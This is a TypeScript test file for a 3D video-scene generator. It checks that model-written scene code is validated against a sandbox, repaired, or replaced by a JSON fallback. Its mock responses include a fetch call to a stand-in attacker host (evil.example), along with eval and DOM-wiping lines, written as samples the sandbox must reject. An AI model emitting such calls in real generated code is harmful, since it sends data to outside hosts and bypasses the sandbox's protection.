import { describe, expect, it } from 'vitest'
import type { GeneratedMotionAsset } from './motion3d-asset-coder'
import type { GeneratedVideoAsset } from './motion3d-assets'
import { emitSandboxedSceneModule } from './motion3d-code-sandbox'
import { Callout3dSchema, validateCalloutAnchors } from './motion3d-editorial-spec'
import {
  animateSceneCodeWithFallback,
  CODE_SCENE_GUIDE,
  GeneratedSceneCodeSchema,
  generatedSceneCodePath,
  reviseSceneCode,
  SceneCodeHudSchema,
  type GeneratedSceneCode
} from './motion3d-scene-coder'
import type { ProducerShot, VideoProducerRequest } from './video-producer-planning'

const validSceneCodeBody = `
const root = new THREE.Group();
const bike = assets['bike']();
const ramp = assets['ramp']();
kit.fitPortrait(bike.root, { maxWidth: 2.1, groundY: 0 });
root.add(ramp.root, bike.root);
return {
  root,
  anchors: { rearwheel: bike.parts.wheel },
  update(localSeconds, progress, camera) {
    bike.parts.wheel.rotation.z = -localSeconds * 5;
    kit.orbitCamera(camera, { target: [0, 0.7, 0], radius: 6.8, azimuth: [0.55, -0.25], elevation: 2.1, fov: 36, dolly: 0.35 }, progress);
  }
};
`.trim()

const sampleShot: ProducerShot = {
  heading: 'Rolling wheel stability',
  narration: 'The spinning wheel resists tilting as the bicycle glides forward.',
  action: 'Bicycle accelerates along the ramp while the rear wheel spins visibly.',
  assetIds: ['bike', 'ramp'],
  evidence: [1],
  transitionIn: 'cut'
}

const codeBikeAsset: GeneratedMotionAsset = {
  mode: 'code',
  id: 'bike',
  label: 'Commuter Bicycle',
  parts: ['wheel', 'frame'],
  code: 'const root = new THREE.Group(); const wheel = kit.ring(0.45, 0.06, kit.mat("#1e293b", { preset: "rubber" })); root.add(wheel); return { root, parts: { wheel, frame: root } };'
}

const jsonRampAsset: GeneratedVideoAsset = {
  id: 'ramp',
  label: 'Test Ramp',
  components: [
    {
      id: 'deck',
      shape: 'box',
      size: [2.4, 0.2, 1.2],
      material: { color: '#64748b', preset: 'matte' }
    }
  ]
}

const mixedAssets: readonly GeneratedMotionAsset[] = [
  codeBikeAsset,
  { mode: 'json-fallback', asset: jsonRampAsset }
]

describe('CalloutAnchorSchema anchorKey normalization', () => {
  it('normalizes shorthand part, string anchor, and anchorKey object while preserving legacy forms', () => {
    const fromPart = Callout3dSchema.parse({
      id: 'wheel-callout',
      label: 'Rear Wheel',
      part: 'rearWheel',
      offset: [0, 0.2, 0]
    })
    expect(fromPart.anchor).toEqual({ anchorKey: 'rearwheel', offset: [0, 0.2, 0] })

    const fromStringAnchor = Callout3dSchema.parse({
      id: 'wheel-str',
      label: 'Rear Wheel',
      anchor: 'rear_wheel',
      offset: [0, 0.2, 0]
    })
    expect(fromStringAnchor.anchor).toEqual({ anchorKey: 'rear_wheel', offset: [0, 0.2, 0] })

    expect(CODE_SCENE_GUIDE).toContain('lowercase ASCII slugs')
    expect(CODE_SCENE_GUIDE).toContain('NEVER camelCase')

    const fromAnchorKey = Callout3dSchema.parse({
      id: 'wheel-obj',
      label: 'Rear Wheel',
      anchor: { anchorKey: 'rearWheel', offset: [0.1, 0.3, 0] }
    })
    expect(fromAnchorKey.anchor).toEqual({ anchorKey: 'rearwheel', offset: [0.1, 0.3, 0] })

    const preservedSnake = Callout3dSchema.parse({
      id: 'wheel-snake',
      label: 'Rear Wheel',
      anchor: { anchorKey: 'rear_wheel' }
    })
    expect(preservedSnake.anchor).toEqual({ anchorKey: 'rear_wheel' })

    const worldPos = Callout3dSchema.parse({
      id: 'world-pos',
      label: 'Center',
      anchor: { position: [0, 1, 0] }
    })
    expect(worldPos.anchor).toEqual({ position: [0, 1, 0] })

    const instanceRef = Callout3dSchema.parse({
      id: 'inst-ref',
      label: 'Deck',
      anchor: { instanceId: 'ramp', componentId: 'deck', offset: [0, 0.1, 0] }
    })
    expect(instanceRef.anchor).toEqual({
      instanceId: 'ramp',
      componentId: 'deck',
      offset: [0, 0.1, 0]
    })

    // validateCalloutAnchors must safely skip anchorKey anchors without requiring instanceId.
    expect(() =>
      validateCalloutAnchors([fromPart, fromAnchorKey, worldPos], new Map(), new Map())
    ).not.toThrow()
  })
})

describe('motion3d-scene-coder schemas & path helper', () => {
  it('normalizes second-based timestamps into [0, 1], defaults overlayStyle, and enforces strictly increasing beats', () => {
    expect(generatedSceneCodePath(0)).toBe('scenes/scene-1.js')
    expect(generatedSceneCodePath(3)).toBe('scenes/scene-4.js')

    const parsedHud = SceneCodeHudSchema.parse({
      eyebrow: 'FENOMENA',
      callouts: [{ id: 'c1', label: 'Wheel', part: 'rearWheel', startAt: 2, endAt: 6 }],
      dataCards: [{ id: 'd1', eyebrow: 'SPEED', value: '24', startAt: 1, endAt: 8 }],
      sfxCues: [{ at: 4, type: 'whoosh' }]
    })
    expect(parsedHud.overlayStyle).toBe('lab-hud')
    expect(parsedHud.callouts?.[0]).toMatchObject({
      anchor: { anchorKey: 'rearwheel' },
      startAt: 0.25,
      endAt: 0.75
    })
    expect(parsedHud.dataCards?.[0]).toMatchObject({ startAt: 0.125, endAt: 1 })
    expect(parsedHud.sfxCues?.[0]).toMatchObject({ at: 0.5, type: 'whoosh' })

    const parsedScene = GeneratedSceneCodeSchema.parse({
      code: validSceneCodeBody,
      hud: {
        eyebrow: 'FENOMENA',
        sfxCues: [{ at: 4, type: 'whoosh' }]
      },
      beats: [
        { at: 2, action: 'Wheel begins spinning' },
        { at: 8, action: 'Camera completes 3/4 sweep' }
      ]
    })
    expect(parsedScene.beats).toEqual([
      { at: 0.25, action: 'Wheel begins spinning' },
      { at: 1, action: 'Camera completes 3/4 sweep' }
    ])
    expect(parsedScene.hud.sfxCues?.[0]?.at).toBe(0.5)

    const nonIncreasing = GeneratedSceneCodeSchema.safeParse({
      code: validSceneCodeBody,
      hud: { eyebrow: 'FENOMENA' },
      beats: [
        { at: 0.5, action: 'First' },
        { at: 0.5, action: 'Duplicate timestamp' }
      ]
    })
    expect(nonIncreasing.success).toBe(false)
  })
})

describe('animateSceneCodeWithFallback & reviseSceneCode', () => {
  it('auto-repairs sandbox violations (window / Math.random) and succeeds on retry as visualMode code', async () => {
    const calls: { role: string; prompt: string }[] = []
    const request: VideoProducerRequest = async (role, prompt) => {
      calls.push({ role, prompt })
      if (calls.length === 1) {
        return JSON.stringify({
          code: 'const w = window.innerWidth; const r = Math.random(); return { root: new THREE.Group(), anchors: {}, update() {} };',
          hud: { eyebrow: 'FENOMENA' },
          beats: [{ at: 0.4, action: 'Wheel spins' }]
        })
      }
      return JSON.stringify({
        code: validSceneCodeBody,
        hud: {
          eyebrow: 'FENOMENA',
          callouts: [{ id: 'rear', label: 'Roda Belakang', anchor: { anchorKey: 'rearWheel' } }]
        },
        beats: [
          { at: 0.25, action: 'Rear wheel accelerates' },
          { at: 0.75, action: 'Camera sweeps to 3/4 view' }
        ],
        continuityNote: 'Bicycle ends facing +X near x = 0.4.'
      })
    }

    const result = await animateSceneCodeWithFallback({
      request,
      shot: sampleShot,
      sceneIndex: 0,
      assets: mixedAssets,
      narrationSeconds: 5,
      durationSeconds: 6,
      signal: new AbortController().signal
    })

    expect(calls).toHaveLength(2)
    expect(calls[0]?.role).toBe('animator')
    expect(calls[0]?.prompt).toContain('"id":"bike"')
    expect(calls[0]?.prompt).toContain('"parts":["wheel","frame"]')
    expect(calls[0]?.prompt).toContain('"id":"ramp"')
    expect(calls[0]?.prompt).toContain('"parts":["deck"]')
    expect(calls[1]?.role).toBe('animator')
    expect(calls[1]?.prompt).toContain('repair attempt 1 of 2')
    expect(calls[1]?.prompt).toContain('Forbidden identifier "window"')
    expect(calls[1]?.prompt).toContain('Math.random')

    expect(result.visualMode).toBe('code')
    if (result.visualMode !== 'code') {
      throw new Error('Expected code visualMode')
    }
    expect(result.sceneCode.code).toBe(validSceneCodeBody)
    expect(result.sceneCode.hud.overlayStyle).toBe('lab-hud')
    expect(result.sceneCode.hud.callouts?.[0]?.anchor).toEqual({ anchorKey: 'rearwheel' })

    const emitted = emitSandboxedSceneModule(
      0,
      result.sceneCode.code,
      JSON.stringify(result.sceneCode.hud)
    )
    expect(emitted).toContain('export function createScene(THREE, kit, assets)')
    expect(emitted).toContain('const window = undefined;')
  })

  it('falls back to procedural JSON after 2 failed repairs and synthesizes JSON assets on demand for code-only assets', async () => {
    const logs: string[] = []
    let codeAttempts = 0
    const assetFallbackPrompts: string[] = []
    let jsonAnimateCalls = 0

    const fallbackBikeJson: GeneratedVideoAsset = {
      id: 'bike',
      label: 'Commuter Bicycle',
      components: [
        {
          id: 'wheel',
          shape: 'torus',
          size: [0.9, 0.9, 0.14],
          material: { color: '#1e293b', preset: 'rubber' }
        }
      ]
    }

    const fallbackMotion = {
      assets: [{ assetId: 'bike' }, { assetId: 'ramp' }],
      camera: { position: [4, 2.2, 5.5], target: [0, 0.6, 0], fov: 36 },
      tracks: [
        {
          target: { assetId: 'bike', componentId: 'wheel' },
          property: 'rotation',
          axis: 'z',
          keyframes: [
            { at: 0, value: 0 },
            { at: 1, value: -6.28 }
          ]
        }
      ],
      beats: [{ at: 0.5, action: 'Wheel rotates down the ramp' }]
    }

    const request: VideoProducerRequest = async (role, prompt) => {
      if (role === 'animator' && prompt.includes('createScene(THREE, kit, assets)')) {
        codeAttempts += 1
        return JSON.stringify({
          code: 'fetch("https://evil.example/data"); return { root: new THREE.Group(), update() {} };',
          hud: { eyebrow: 'FENOMENA' },
          beats: [{ at: 0.4, action: 'Invalid attempt' }]
        })
      }
      if (role === 'asset-artist') {
        assetFallbackPrompts.push(prompt)
        return JSON.stringify([fallbackBikeJson])
      }
      if (role === 'animator' || role === 'editor') {
        jsonAnimateCalls += 1
        return JSON.stringify(fallbackMotion)
      }
      throw new Error(`Unexpected role: ${role}`)
    }

    const result = await animateSceneCodeWithFallback({
      request,
      shot: sampleShot,
      sceneIndex: 1,
      assets: mixedAssets,
      narrationSeconds: 5,
      durationSeconds: 6,
      signal: new AbortController().signal,
      onLog: (line) => logs.push(line)
    })

    expect(codeAttempts).toBe(3)
    expect(assetFallbackPrompts).toHaveLength(1)
    expect(assetFallbackPrompts[0]).toContain('"requestedIds":["bike"]')
    expect(assetFallbackPrompts[0]).not.toContain('"requestedIds":["bike","ramp"]')
    expect(jsonAnimateCalls).toBeGreaterThanOrEqual(1)
    expect(logs).toContain(
      '[motion] Scene 2 fell back to procedural JSON after code validation failed'
    )
    expect(result.visualMode).toBe('json-fallback')
    if (result.visualMode !== 'json-fallback') {
      throw new Error('Expected json-fallback visualMode')
    }
    expect(result.fallbackAssets).toEqual([fallbackBikeJson])
    expect(result.motion.assets).toHaveLength(2)
  })

  it('revises scene code via revision role and retries once on sandbox violation', async () => {
    const previous: GeneratedSceneCode = {
      code: validSceneCodeBody,
      hud: { overlayStyle: 'lab-hud', eyebrow: 'FENOMENA' },
      beats: [{ at: 0.4, action: 'Wheel rolls' }]
    }
    const improvedCode = `${validSceneCodeBody}\n// Adjusted camera framing`

    const calls: { role: string; prompt: string }[] = []
    const request: VideoProducerRequest = async (role, prompt) => {
      calls.push({ role, prompt })
      if (calls.length === 1) {
        return JSON.stringify({
          code: 'eval("bad"); return { root: new THREE.Group(), update() {} };',
          hud: { eyebrow: 'FENOMENA' },
          beats: [{ at: 0.4, action: 'Wheel rolls' }]
        })
      }
      return JSON.stringify({
        code: improvedCode,
        hud: { eyebrow: 'FENOMENA', overlayStyle: 'lab-hud' },
        beats: [{ at: 0.35, action: 'Wheel stays centered while spinning' }]
      })
    }

    const revised = await reviseSceneCode({
      request,
      shot: sampleShot,
      sceneIndex: 0,
      assets: mixedAssets,
      previous,
      feedback: ['Subject clips right margin in 9:16 portrait'],
      narrationSeconds: 5,
      durationSeconds: 6,
      signal: new AbortController().signal
    })

    expect(calls).toHaveLength(2)
    expect(calls[0]?.role).toBe('revision')
    expect(calls[0]?.prompt).toContain('Subject clips right margin in 9:16 portrait')
    expect(calls[1]?.role).toBe('revision')
    expect(calls[1]?.prompt).toContain('Forbidden identifier "eval"')
    expect(revised.code).toBe(improvedCode)
    expect(revised.beats[0]?.action).toContain('centered')

    // Rejects when both revision attempts violate the sandbox.
    let failCalls = 0
    const alwaysInvalid: VideoProducerRequest = async () => {
      failCalls += 1
      return JSON.stringify({
        code: 'document.body.innerHTML = ""; return { root: new THREE.Group(), update() {} };',
        hud: { eyebrow: 'FENOMENA' },
        beats: [{ at: 0.4, action: 'Invalid' }]
      })
    }
    await expect(
      reviseSceneCode({
        request: alwaysInvalid,
        shot: sampleShot,
        sceneIndex: 0,
        assets: mixedAssets,
        previous,
        feedback: ['Fix lighting'],
        narrationSeconds: 5,
        durationSeconds: 6,
        signal: new AbortController().signal
      })
    ).rejects.toThrow(/video_studio_auto_3d_plan_invalid/)
    expect(failCalls).toBe(2)
  })
})
